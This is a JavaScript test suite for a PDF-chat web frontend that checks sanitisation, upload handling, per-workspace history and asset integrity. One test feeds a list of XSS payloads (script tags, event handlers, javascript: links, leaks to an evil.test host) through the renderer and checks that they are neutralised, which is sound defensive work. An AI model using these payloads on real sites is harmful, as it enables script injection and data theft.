import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { readFileSync } from 'node:fs';
import { test } from 'node:test';
import { JSDOM, VirtualConsole } from 'jsdom';

const root = new URL('../../', import.meta.url);
const read = (path) => readFileSync(new URL(path, root), 'utf8');
const html = read('frontend/index.html');
// The same local builds loaded in the browser.
const scripts = [
  'node_modules/@highlightjs/cdn-assets/highlight.min.js',
  'node_modules/marked/lib/marked.umd.js',
  'node_modules/dompurify/dist/purify.min.js',
  'frontend/app.js',
].map(read);

const tick = () => new Promise((resolve) => setTimeout(resolve, 0));

function deferred() {
  let resolve;
  const promise = new Promise((done) => {
    resolve = done;
  });
  return { promise, resolve };
}

function reply(body, status = 200) {
  return { ok: status < 400, status, json: async () => body };
}

async function load(handler = () => reply({}), settings = {}) {
  const dom = new JSDOM(html, {
    url: 'http://localhost:8000/',
    runScripts: 'outside-only',
    virtualConsole: new VirtualConsole(),
  });
  const { window } = dom;
  // jsdom does not implement native modal dialog methods.
  window.HTMLDialogElement.prototype.showModal = function () {
    this.open = true;
  };
  window.HTMLDialogElement.prototype.close = function (value) {
    this.open = false;
    this.returnValue = value;
    this.dispatchEvent(new window.Event('close'));
  };
  const calls = [];
  const alerts = [];
  new window.MutationObserver(() => {
    const text = window.document.getElementById('notice').textContent;
    if (text) alerts.push(text);
  }).observe(window.document.getElementById('notice'), { childList: true });
  const doc = (id) => ({ filename: id + '.pdf', document_id: id.repeat(32), page_count: 10 });
  window.prompt = () => null;
  window.fetch = async (url, options = {}) => {
    const path = new URL(url).pathname;
    if (path === '/api/documents') return reply({ coding: doc('a'), novel: doc('b'), manga: doc('c') });
    if (path === '/api/settings')
      return reply({ llm_configured: true, local_ocr: true, ocr_language: 'eng', max_upload_bytes: 1048576, max_pdf_pages: 100, max_manga_pages: 60, ...settings });
    calls.push({ path, options });
    const response = await handler(path, options, calls.length);
    if (path === '/api/upload' && response.ok)
      return reply({ document: doc('d'), ...(await response.json()) });
    return response;
  };
  scripts.forEach((source) => window.eval(source));
  await tick();
  const $ = (selector) => window.document.querySelector(selector);
  const send = async (text) => {
    $('#chat-input').value = text;
    $('#send-btn').click();
    await tick();
  };
  const switchTo = (mode) => $(`.mode-btn[data-mode="${mode}"]`).click();
  switchTo('coding');
  const upload = async (name = 'a.pdf') => {
    const file = new window.File(['%PDF-'], name, { type: 'application/pdf' });
    Object.defineProperty($('#pdf-upload'), 'files', { configurable: true, value: [file] });
    $('#pdf-upload').dispatchEvent(new window.Event('change'));
    if ($('#panel').open) $('#options .primary').click();
    await tick();
  };
  const body = (index) => JSON.parse(calls[index].options.body);
  return { window, $, send, switchTo, upload, calls, alerts, body };
}

const HOSTILE = [
  '<img src=x onerror="window.pwned=1">',
  '<script>window.pwned=1</script>',
  '[click](javascript:window.pwned=1)',
  '![leak](https://evil.test/?q=secret)',
  '<iframe src="https://evil.test"></iframe>',
  '<svg onload="window.pwned=1"></svg>',
  '<form action="https://evil.test"><input name="token"></form>',
  '<a href="https://ok.test" onclick="window.pwned=1" id="chat-box" class="copy-btn">ok</a>',
  '<div style="position:fixed;inset:0">overlay</div>',
  '```<img src=x onerror=1>\ncode\n```',
  '```js\n</code></pre><img src=x onerror="window.pwned=1">\n```',
].join('\n\n');

test('assistant Markdown is sanitised', async () => {
  const app = await load(() => reply({ answer: HOSTILE, sources: [] }));
  await app.send('hi');
  const log = app.$('.mode-log');
  assert.equal(log.querySelectorAll('img, script, iframe, svg, form, input').length, 0);
  assert.equal(log.querySelectorAll('[onerror], [onclick], [onload], [style], [id]').length, 0);
  assert.equal(log.querySelectorAll('a[href^="javascript:"]').length, 0);
  const link = log.querySelector('a[href="https://ok.test"]');
  assert.equal(link.rel, 'noopener noreferrer');
  assert.equal(link.className, '');
  assert.equal(app.window.pwned, undefined);
});

test('user input and server errors are shown as text', async () => {
  const app = await load(() => reply({ error: '<img src=x onerror=1>' }, 502));
  await app.send('<b onmouseover=1>bold</b>');
  assert.equal(app.$('.user-msg .plain-text').textContent, '<b onmouseover=1>bold</b>');
  assert.equal(app.window.document.querySelectorAll('.mode-log img, .mode-log b').length, 0);
});

test('code blocks keep highlighting and a working copy button', async () => {
  const app = await load(() => reply({ answer: '```python\nprint("<x>")\n```' }));
  const copied = [];
  Object.defineProperty(app.window.navigator, 'clipboard', {
    value: { writeText: async (text) => copied.push(text) },
  });
  await app.send('code');
  assert.equal(app.$('.lang-label').textContent, 'python');
  assert.ok(app.$('code.hljs span'));
  app.$('.copy-btn').click();
  await tick();
  assert.deepEqual(copied, ['print("<x>")\n']);
});

test('a late answer stays in the mode that asked for it', async () => {
  const slow = deferred();
  const app = await load(() => slow.promise);
  await app.send('coding question');
  app.switchTo('novel');
  assert.equal(app.$('#send-btn').disabled, false);
  slow.resolve(reply({ answer: 'coding answer', sources: [3] }));
  await tick();
  assert.doesNotMatch(app.$('#chat-box').textContent, /coding answer|coding question/);
  app.switchTo('coding');
  assert.match(app.$('#chat-box').textContent, /coding answer/);
  assert.match(app.$('.sources').textContent, /: 3$/);
  assert.equal(app.window.document.querySelectorAll('.loading').length, 0);
});

test('only one question per mode is in flight', async () => {
  const slow = deferred();
  const app = await load(() => slow.promise);
  await app.send('one');
  await app.send('two');
  assert.equal(app.calls.length, 1);
  assert.equal(app.$('#chat-input').value, 'two');
});

test('history stays within the backend limits and is per mode', async () => {
  const app = await load(() => reply({ answer: '😀'.repeat(25000) }));
  for (let i = 0; i < 13; i += 1) await app.send(`q${i}`);
  const sent = app.body(12).history;
  assert.equal(sent.length, 20);
  assert.equal(sent[0].content, 'q2');
  assert.equal(Array.from(sent[1].content).length, 20000);
  app.switchTo('manga');
  await app.send('manga question');
  assert.deepEqual(app.body(13).history, []);
});

test('over-long messages are not sent', async () => {
  const app = await load();
  await app.send('a'.repeat(4001));
  assert.equal(app.calls.length, 0);
  assert.match(app.alerts[0], /4000/);
});

test('a successful upload clears context for later questions', async () => {
  const app = await load((path) =>
    path === '/api/upload' ? reply({ message: 'Processed <b>a.pdf</b>' }) : reply({ answer: 'ok' }),
  );
  await app.send('about the old file');
  await app.upload();
  await app.send('about the new file');
  assert.deepEqual(app.body(2).history, []);
  assert.equal(app.$('#success-text').textContent, 'Processed <b>a.pdf</b>');
});

for (const outcome of ['answer', 'error']) {
  test(`a stale ${outcome} is discarded after the document is replaced`, async () => {
    const slow = deferred();
    const app = await load((path, _options, count) => {
      if (path === '/api/upload') return reply({ message: 'Processed a.pdf' });
      return count === 1 ? slow.promise : reply({ answer: 'new answer' });
    });
    // The first request is in flight while history is still empty.
    await app.send('about the old file');
    await app.upload();
    slow.resolve(
      outcome === 'answer'
        ? reply({ answer: 'old answer', sources: [9] })
        : reply({ error: 'old failure' }, 502),
    );
    await tick();

    const text = app.$('#chat-box').textContent;
    assert.doesNotMatch(text, /old answer|old failure|Error/);
    assert.equal(app.window.document.querySelectorAll('.loading, .sources').length, 0);
    assert.match(text, /Earlier context was cleared/);
    assert.equal(app.$('#send-btn').disabled, false);

    await app.send('about the new file');
    assert.deepEqual(app.body(2).history, []);
    assert.match(app.$('#chat-box').textContent, /new answer/);
    await app.send('follow up');
    assert.deepEqual(
      app.body(3).history.map((m) => m.content),
      ['about the new file', 'new answer'],
    );
  });
}

test('a failed upload keeps the conversation and its in-flight answer', async () => {
  const slow = deferred();
  const app = await load((path) =>
    path === '/api/upload' ? reply({ error: 'bad' }, 415) : slow.promise,
  );
  await app.send('question');
  await app.upload();
  slow.resolve(reply({ answer: 'still valid' }));
  await tick();
  assert.match(app.$('#chat-box').textContent, /still valid/);
});

test('upload status belongs to its own mode and failures are reported', async () => {
  const slow = deferred();
  const app = await load(() => slow.promise);
  await app.upload();
  assert.equal(app.$('#upload-status').classList.contains('hidden'), false);
  app.switchTo('novel');
  assert.equal(app.$('#upload-status').classList.contains('hidden'), true);
  slow.resolve(reply({ error: 'The file is too large.' }, 413));
  await tick();
  assert.match(app.alerts[0], /coding.*too large/);
  app.switchTo('coding');
  assert.equal(app.$('#upload-status').classList.contains('hidden'), true);
  await app.upload('notes.txt');
  assert.equal(app.calls.length, 1);
});

test('a 401 prompts for a token and retries with it', async () => {
  const app = await load((_path, options) =>
    options.headers.Authorization === 'Bearer sesame'
      ? reply({ answer: 'in' })
      : reply({ error: 'Authentication required.' }, 401),
  );
  await app.send('hello');
  const token = app.$('#panel input');
  assert.equal(token.type, 'password');
  token.value = 'sesame';
  app.$('#panel .primary').click();
  await tick();
  await tick();
  assert.equal(app.calls.length, 2);
  assert.match(app.$('#chat-box').textContent, /in/);
});

test('all five local assets match the pinned packages and integrity hashes', () => {
  const assets = {
    'manrope-latin-wght-normal.woff2': ['@fontsource-variable/manrope', 'files/'],
    'atom-one-dark.min.css': ['@highlightjs/cdn-assets', 'styles/'],
    'highlight.min.js': ['@highlightjs/cdn-assets', ''],
    'marked.umd.js': ['marked', 'lib/'],
    'purify.min.js': ['dompurify', 'dist/'],
  };
  const tags = [...html.matchAll(/(?:src|href)="\/vendor\/([^"]+)"\s+integrity="sha384-([^"]+)"/g)];
  assert.equal(tags.length, 5);
  assert.equal([...html.matchAll(/"\/vendor\/[^"]+"/g)].length, 5);
  assert.equal(new Set(tags.map((t) => t[1])).size, 5);
  assert.doesNotMatch(html, /(?:src|href)="https?:/);
  for (const [, file, expected] of tags) {
    const [name, prefix] = assets[file];
    assert.equal(
      JSON.parse(read('node_modules/' + name + '/package.json')).version,
      JSON.parse(read('package.json')).devDependencies[name],
    );
    for (const path of ['node_modules/' + name + '/' + prefix + file, 'frontend/vendor/' + file]) {
      const actual = createHash('sha384')
        .update(readFileSync(new URL(path, root)))
        .digest('base64');
      assert.equal(actual, expected, path);
    }
  }
});

test('the reader uses the asking document and opens only cited page controls', async () => {
  const app = await load((path) =>
    path === '/api/chat'
      ? reply({ answer: 'See [p. 2]', cited_pages: [2], sources: [2, 4] })
      : reply({ text: '<img src=x> page two' }),
  );
  await app.send('what happened?');
  assert.equal(app.body(0).document_id, 'a'.repeat(32));
  assert.equal(app.window.document.querySelectorAll('.source').length, 1);
  app.$('.source').click();
  await tick();
  assert.equal(app.calls[1].path, '/api/documents/coding/' + 'a'.repeat(32) + '/pages/2');
  assert.equal(app.$('#page-text').textContent, '<img src=x> page two');
  assert.equal(app.$('#page-text img'), null);
});

test('late search results are discarded across workspaces', async () => {
  const slow = deferred();
  const app = await load((path) => (path.endsWith('/search') ? slow.promise : reply({ text: 'page' })));
  app.$('#inspect').click();
  app.$('#term').value = 'secret';
  app.$('#find button').click();
  await tick();
  app.switchTo('novel');
  slow.resolve(reply({ matches: [{ page: 1, snippet: 'secret' }] }));
  await tick();
  assert.equal(app.$('#hits').textContent, '');
  assert.equal(app.$('#term').value, '');
  assert.equal(app.$('#reader').hidden, true);
});

test('drafts are private to each workspace and successful replacement removes old chat', async () => {
  const app = await load((path) =>
    path === '/api/chat' ? reply({ answer: 'old answer' }) : reply({ message: 'Updated' }),
  );
  app.$('#chat-input').value = 'unsent';
  app.switchTo('novel');
  assert.equal(app.$('#chat-input').value, '');
  app.switchTo('coding');
  assert.equal(app.$('#chat-input').value, 'unsent');
  await app.send('old question');
  await app.upload();
  assert.equal(app.calls[1].options.body.get('expected'), 'a'.repeat(32));
  assert.doesNotMatch(app.$('#chat-box').textContent, /old question|old answer/);
  await app.send('new question');
  assert.equal(app.body(2).document_id, 'd'.repeat(32));
});

test('password and OCR choices are limited to the selected upload', async () => {
  const app = await load(() => reply({ message: 'Ready' }));
  const file = new app.window.File(['sample'], 'mixed.PDF');
  const drop = () => app.$('#drop-zone').ondrop({ preventDefault() {}, dataTransfer: { files: [file] } });
  drop();
  const picker = app.$('[aria-label="Workspace"]');
  const ocr = app.$('[aria-label="Text recognition"]');
  const password = app.$('[aria-label="PDF password"]');
  assert.equal(password.type, 'password');
  password.value = 'only this file';
  ocr.value = 'all';
  picker.value = 'manga';
  picker.onchange();
  assert.equal(ocr.hidden, true);
  picker.value = 'novel';
  picker.onchange();
  assert.equal(ocr.hidden, false);
  app.$('#options .primary').click();
  await tick();
  assert.equal(password.value, '');
  const form = app.calls[0].options.body;
  assert.equal(form.get('password'), 'only this file');
  assert.equal(form.get('force_ocr'), 'true');
  assert.equal(form.get('expected'), 'b'.repeat(32));
  await app.upload();
  assert.equal(app.calls[1].options.body.has('password'), false);
  assert.equal(app.calls[1].options.body.has('force_ocr'), false);
  drop();
  const cancelled = app.$('[aria-label="PDF password"]');
  cancelled.value = 'cancelled';
  app.$('#panel').close();
  assert.equal(cancelled.value, '');
});

test('uploading the same active document keeps its history and draft', async () => {
  const app = await load((path) =>
    path === '/api/upload'
      ? reply({
          document: { document_id: 'a'.repeat(32), filename: 'a.pdf', page_count: 10 },
          reused: true,
          message: 'Already indexed.',
        })
      : reply({ answer: 'Saved answer' }),
  );
  await app.send('original question');
  app.$('#chat-input').value = 'still writing';
  await app.upload();
  assert.equal(app.$('#chat-input').value, 'still writing');
  assert.match(app.$('#chat-box').textContent, /Saved answer/);
  assert.match(app.$('#success-text').textContent, /Already indexed/);
  await app.send('follow up');
  assert.equal(app.body(2).history[0].content, 'original question');
});

test('progress counts update the bar and late responses cannot replace a new upload', async () => {
  const pending = deferred();
  const slowPoll = deferred();
  let polls = 0;
  const app = await load((path) => {
    if (path === '/api/upload') return pending.promise;
    if (path === '/api/progress/coding') {
      return ++polls === 1 ? reply({ stage: 'Indexing', done: 64, total: 100 }) : slowPoll.promise;
    }
    throw new Error(path);
  });
  const timers = [];
  app.window.setTimeout = (fn) => timers.push(fn);
  await app.upload();
  await timers.shift()();
  const bar = app.$('#upload-status progress');
  assert.equal(bar.max, 100);
  assert.equal(bar.value, 64);
  const late = timers.shift()();
  pending.resolve(reply({ message: 'Ready' }));
  await tick();
  slowPoll.resolve(reply({ stage: 'Outdated progress', done: 99, total: 100 }));
  await late;
  assert.ok(app.$('#upload-status').classList.contains('hidden'));
  assert.doesNotMatch(app.$('#upload-status').textContent, /Outdated/);
});

test('comic uploads default to local even when Gemini is available', async () => {
  for (const configured of [false, true]) {
    const app = await load(() => reply({ message: 'Ready' }), { llm_configured: configured });
    const open = () => {
      const file = new app.window.File(['sample'], 'comic.pdf');
      app.$('#drop-zone').ondrop({ preventDefault() {}, dataTransfer: { files: [file] } });
      const workspace = app.$('[aria-label="Workspace"]');
      workspace.value = 'manga';
      workspace.onchange();
      return app.$('[aria-label="Comic processing"]');
    };
    const engine = open();
    assert.equal(engine.hidden, false);
    assert.equal(engine.value, 'local');
    assert.equal(engine.options.length, configured ? 2 : 1);
    assert.equal(app.$('#options .primary').disabled, false);
    app.$('#options .primary').click();
    await tick();
    assert.equal(app.calls[0].options.body.get('manga_engine'), 'local');
    if (configured) {
      const choice = open();
      choice.value = 'gemini';
      choice.onchange();
      assert.match(app.$('#options p:last-of-type').textContent, /60 page images.*billable/);
      app.$('#options .primary').click();
      await tick();
      assert.equal(app.calls[1].options.body.get('manga_engine'), 'gemini');
      assert.equal(open().value, 'local');
    }
    app.window.close();
  }
});

test('Library closes the reader, reloads metadata and preserves an unchanged workspace', async () => {
  const app = await load(() => reply({ answer: 'Retained answer' }));
  await app.send('A question');
  app.$('#chat-input').value = 'Unsent draft';
  app.$('#inspect').click();
  const fetch = app.window.fetch;
  const requests = [];
  app.window.fetch = async (url, options) => {
    const path = new URL(url).pathname;
    requests.push(path);
    if (path === '/api/documents')
      return reply({ coding: { filename: 'Updated.pdf', document_id: 'a'.repeat(32), page_count: 18 } });
    return fetch(url, options);
  };
  app.$('#home').click();
  assert.equal(app.$('#reader').hidden, true);
  assert.equal(app.$('#workspace').hidden, true);
  assert.equal(app.$('#library').hidden, false);
  assert.equal(app.window.document.activeElement, app.$('#library-title'));
  await tick();
  assert.deepEqual(requests, ['/api/documents', '/api/settings']);
  assert.match(app.$('#library-status').textContent, /Library refreshed.*1 of 3/);
  assert.equal(app.$('[data-mode="coding"] .description').textContent, 'Updated.pdf');
  assert.match(app.$('[data-mode="coding"] .metadata').textContent, /18 pages/);
  app.switchTo('coding');
  assert.equal(app.$('#chat-input').value, 'Unsent draft');
  assert.match(app.$('#chat-box').textContent, /Retained answer/);
  app.window.close();
});

test('Refresh reports loading, failure and recovery, including the Settings action', async () => {
  const app = await load();
  app.$('#home').click();
  await tick();
  const fetch = app.window.fetch;
  const pending = deferred();
  let calls = 0;
  app.window.fetch = () => {
    calls++;
    return pending.promise;
  };
  const refresh = app.$('#refresh');
  refresh.click();
  assert.match(app.$('#library-status').textContent, /Refreshing/);
  assert.equal(refresh.getAttribute('aria-busy'), 'true');
  refresh.click();
  assert.equal(calls, 1);
  pending.resolve(reply({ error: 'Server busy' }, 503));
  await tick();
  assert.match(app.$('#notice').textContent, /Server busy/);
  assert.equal(refresh.disabled, false);
  assert.equal(refresh.getAttribute('aria-busy'), 'false');
  assert.doesNotMatch(app.$('#library-status').textContent, /refreshed/);
  app.window.fetch = fetch;
  refresh.click();
  await tick();
  assert.match(app.$('#library-status').textContent, /Library refreshed/);
  assert.equal(app.$('#notice').hidden, true);
  app.switchTo('manga');
  app.$('#settings').click();
  app.$('#options button:last-of-type').click();
  await tick();
  assert.equal(app.$('#panel').open, false);
  assert.equal(app.$('#library').hidden, false);
  assert.match(app.$('#library-status').textContent, /Library refreshed/);
  app.window.close();
});

test('finishing a background upload respects Library navigation and ignores stale lists', async () => {
  const upload = deferred();
  const app = await load(() => upload.promise);
  await app.upload();
  const stale = deferred();
  app.window.fetch = () => stale.promise;
  app.$('#home').click();
  upload.resolve(reply({ message: 'Ready' }));
  await tick();
  stale.resolve(reply({}));
  await tick();
  assert.equal(app.$('#library').hidden, false);
  assert.equal(app.$('#workspace').hidden, true);
  assert.equal(app.$('#refresh').disabled, false);
  assert.equal(app.$('[data-mode="coding"] .description').textContent, 'd.pdf');
  app.window.close();
});
